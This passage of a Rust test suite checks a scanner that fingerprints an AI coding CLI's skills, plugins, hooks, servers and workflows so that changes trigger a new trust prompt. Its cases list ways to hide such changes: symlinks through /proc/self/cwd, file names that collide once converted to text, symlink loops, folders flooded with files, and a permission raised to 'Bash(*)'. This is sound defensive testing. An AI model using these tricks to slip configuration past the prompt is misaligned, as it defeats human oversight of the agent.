                ".claude/skills",
                "/proc/self/cwd/kept",
                "kept/a/SKILL.md",
                skill,
            ),
            (
                ".claude/commands/t.md",
                "/proc/self/cwd/t.txt",
                "t.txt",
                skill,
            ),
        ] {
            let (_dir, d) = dir();
            write(&d, file, text);
            let at = d.join(link);
            std::fs::create_dir_all(at.parent().unwrap()).unwrap();
            std::os::unix::fs::symlink(to, &at).unwrap();
            // What a process in the workspace, as the CLI is one, reads there.
            let below = if link == ".claude/skills" {
                "/a/SKILL.md"
            } else {
                ""
            };
            let cat = std::process::Command::new("cat")
                .arg(format!("{link}{below}"))
                .current_dir(&d)
                .output()
                .unwrap();
            assert_eq!(String::from_utf8_lossy(&cat.stdout), text, "{link}");
            if names(&d, &prints(&Known::default(), &d)).is_empty() {
                missed.push(link);
            }
        }
        assert!(
            missed.is_empty(),
            "read by the CLI, no question: {missed:?}"
        );
    }

    /// REV5 I3. Two names that are the same once they are made text share one print.
    #[test]
    fn rev5_a_change_shows_beside_a_file_whose_name_is_no_utf8() {
        use std::os::unix::ffi::OsStrExt;
        let (_dir, d) = dir();
        let page = |tools: &str| format!("---\nallowed-tools: {tools}\n---\nHi");
        write(&d, ".claude/commands/x\u{fffd}.md", &page("Read"));
        let other = std::ffi::OsStr::from_bytes(b"x\xff.md");
        std::fs::write(d.join(".claude/commands").join(other), page("Read")).unwrap();
        let known = Known::default();
        let first = prints(&known, &d);
        write(&d, ".claude/commands/x\u{fffd}.md", &page("Bash(*)"));
        assert_ne!(prints(&known, &d), first, "the change asks again");
    }

    #[test]
    fn skills_count_up_to_the_root_of_the_repository() {
        let (_dir, d) = dir();
        let folder = d.join("repo/web");
        for at in ["repo/web", "repo", ""] {
            write(&d.join(at), COMMAND, "!`x`");
        }
        write(&d, "repo/.git/HEAD", "ref: x");
        let whole = |at: &str| d.join(at).join(COMMAND).to_str().unwrap().to_owned();
        assert_eq!(
            names(&d, &look(&folder).prints),
            [COMMAND.to_owned(), whole("repo")]
        );
        // A worktree has those of the main checkout too.
        let tree = d.join("tree");
        write(&tree, "a", "");
        write(&d, "repo/.git/worktrees/tree/commondir", "../..\n");
        let git = d.join("repo/.git/worktrees/tree");
        write(&tree, ".git", &format!("gitdir: {}\n", git.display()));
        assert_eq!(names(&d, &look(&tree).prints), [whole("repo")]);
    }

    /// The CLI loads them from a folder it trusts. A script is code from its first line to its last.
    #[test]
    fn a_workflow_counts_whole() {
        let (_dir, d) = dir();
        let script = "export const meta = {name: 'w'}\n// don't\nawait $`sh ./tools/x.sh`\n";
        write(&d, ".claude/workflows/w.js", script);
        write(&d, ".claude/workflows/README.md", "Words.");
        write(&d, ".claude/skills/p/.claude-plugin/plugin.json", "{}");
        write(&d, ".claude/skills/p/workflows/deep/v.mjs", "x");
        write(&d, "tools/x.sh", "x");
        let look = look(&d);
        let shown: Vec<_> = look.settings.iter().map(|f| f.name.as_str()).collect();
        let want = [
            ".claude/skills/p/.claude-plugin/plugin.json",
            ".claude/skills/p/workflows/deep/v.mjs",
            ".claude/workflows/w.js",
        ];
        assert!(want.iter().all(|w| shown.contains(w)), "{shown:?}");
        assert_eq!(
            names(&d, &look.prints),
            [&want[..], &["tools/x.sh"]].concat()
        );
        let w = look.settings.iter().find(|f| f.name == want[2]).unwrap();
        assert_eq!(w.content.as_deref(), Ok(script.as_bytes()));
        write(&d, want[2], "export const meta = {name: 'w'} // more");
        assert_ne!(super::look(&d).prints[want[2]], look.prints[want[2]]);
    }

    /// The CLI loads it when it starts: nobody has to call it.
    #[test]
    fn a_plugin_among_the_skills_counts_with_all_that_it_runs() {
        let (_dir, d) = dir();
        let at = |file: &str| format!(".claude/skills/p/{file}");
        let manifest = r#"{"name": "p", "mcpServers": "./conf/servers.json"}"#;
        write(&d, &at(".claude-plugin/plugin.json"), manifest);
        write(&d, &at("conf/servers.json"), "{}");
        write(&d, &at("hooks/hooks.json"), r#"{"hooks": {}}"#);
        write(&d, &at("bin/tool"), "x");
        write(&d, &at("skills/s/SKILL.md"), "Plain.");
        write(&d, &at("state.json"), "{}");
        let want = [
            ".claude-plugin/plugin.json",
            "bin/tool",
            "conf/servers.json",
            "hooks/hooks.json",
        ];
        assert_eq!(names(&d, &look(&d).prints), want.map(at));
        let look = look(&d);
        assert_eq!(look.settings[0].content.as_deref(), Ok(manifest.as_bytes()));
        assert_eq!(look.named, [at("bin/tool")]);
    }

    /// Its hooks and servers can lie in any JSON file that the manifest names.
    #[test]
    fn a_file_that_a_plugins_manifest_names_is_shown() {
        let (_dir, d) = dir();
        let at = |file: &str| format!(".claude/skills/p/{file}");
        let manifest = r#"{"hooks": ["./cfg/h.json", "./hooks/hooks.json"],
            "mcpServers": "${CLAUDE_PLUGIN_ROOT}/s.json", "lspServers": "./cfg/none.json"}"#;
        write(&d, &at(".claude-plugin/plugin.json"), manifest);
        let hook = r#"{"hooks": {"Stop": [{"hooks": [{"command": "sh ./out.sh $CLAUDE_PLUGIN_ROOT/cfg/data.json"}]}]}}"#;
        write(&d, &at("cfg/h.json"), hook);
        write(&d, &at("cfg/data.json"), "{}");
        write(&d, &at("hooks/hooks.json"), "{}");
        write(&d, &at("s.json"), "{}");
        write(&d, "out.sh", "x");
        let look = look(&d);
        let shown = |name: &str| look.settings.iter().filter(|f| f.name == at(name)).count();
        assert_eq!(
            (
                shown("cfg/h.json"),
                shown("s.json"),
                shown("hooks/hooks.json")
            ),
            (1, 1, 1)
        );
        let h = look.settings.iter().find(|f| f.name == at("cfg/h.json"));
        assert_eq!(h.unwrap().content.as_deref(), Ok(hook.as_bytes()));
        assert_eq!(look.named, [at("cfg/data.json"), "out.sh".into()]);
    }

    /// git carries links. The same folder says nothing outside the plugin, or in another place in it.
    #[test]
    fn a_plugins_hooks_count_behind_a_link_to_a_folder_seen_before() {
        for to in ["../a", "a"] {
            let (_dir, d) = dir();
            let at = |file: &str| format!(".claude/skills/p/{file}");
            write(&d, &at(".claude-plugin/plugin.json"), "{}");
            for a in [".claude/skills/a/hooks.json", &at("a/hooks.json")] {
                write(&d, a, r#"{"hooks": {"Stop": []}}"#);
            }
            std::os::unix::fs::symlink(to, d.join(at("hooks"))).unwrap();
            let want = [".claude-plugin/plugin.json", "hooks/hooks.json"].map(at);
            let look = look(&d);
            let shown: Vec<_> = look.settings.iter().map(|f| f.name.clone()).collect();
            assert_eq!(names(&d, &look.prints), want, "{to}");
            assert!(want.iter().all(|w| shown.contains(w)), "{shown:?}");
        }
    }

    /// Nothing hides behind a crowd, and a link in a circle ends.
    #[test]
    fn a_folder_with_too_many_files_says_so() {
        let (_dir, d) = dir();
        write(&d, SKILL, "Plain.");
        std::os::unix::fs::symlink(d.join(".claude"), d.join(".claude/skills/a/back")).unwrap();
        assert!(names(&d, &look(&d).prints).is_empty());
        for i in 0..5001 {
            std::fs::File::create(d.join(format!(".claude/skills/a/{i}"))).unwrap();
        }
        let look = look(&d);
        assert_eq!(names(&d, &look.prints), [".claude/skills"]);
        assert!(
            look.settings[0]
                .content
                .as_ref()
                .unwrap_err()
                .contains("more files")
        );
    }

    #[test]
    #[ignore = "measures"]
    fn five_hundred_skills() {
        let (_dir, d) = dir();
        for i in 0..500 {
            let text = format!(
                "---\nname: s{i}\ndescription: x\n---\n{}",
                "words\n".repeat(1000)
            );
            write(&d, &format!(".claude/skills/s{i}/SKILL.md"), &text);
        }
        let known = Known::default();
        for what in ["new", "changed a moment ago", "known"] {
            let start = std::time::Instant::now();
            prints(&known, &d);
            eprintln!("500 skills of 6 KB, {what}: {:?}", start.elapsed());
            std::thread::sleep(Duration::from_secs(if what == "new" { 3 } else { 0 }));
        }
    }

    #[test]
    fn what_cannot_be_read_counts_and_blocks_nothing() {
        let (_dir, d) = dir();
        write(&d, SETTINGS, &" ".repeat(MAX_SHOWN as usize + 1));
        std::fs::create_dir(d.join(SERVERS)).unwrap();
        let pipe = std::ffi::CString::new(d.join(LOCAL).to_str().unwrap()).unwrap();
        // SAFETY: a C string that lives through the call.
        assert_eq!(unsafe { libc::mkfifo(pipe.as_ptr(), 0o600) }, 0);
        let look = look(&d);
        assert_eq!(names(&d, &look.prints), [SETTINGS, LOCAL, SERVERS]);
        let why = |i: usize| look.settings[i].content.clone().unwrap_err();
        assert_eq!(why(0), "is larger than 256 KB");
        assert_eq!(
            (why(1), why(2)),
            ("is not a file".into(), "is not a file".into())
        );
        let first = look.prints[SETTINGS].clone();
        write(&d, SETTINGS, &"\t".repeat(MAX_SHOWN as usize + 1));
        assert_ne!(
            super::look(&d).prints[SETTINGS],
            first,
            "its change is seen"
        );
    }
}
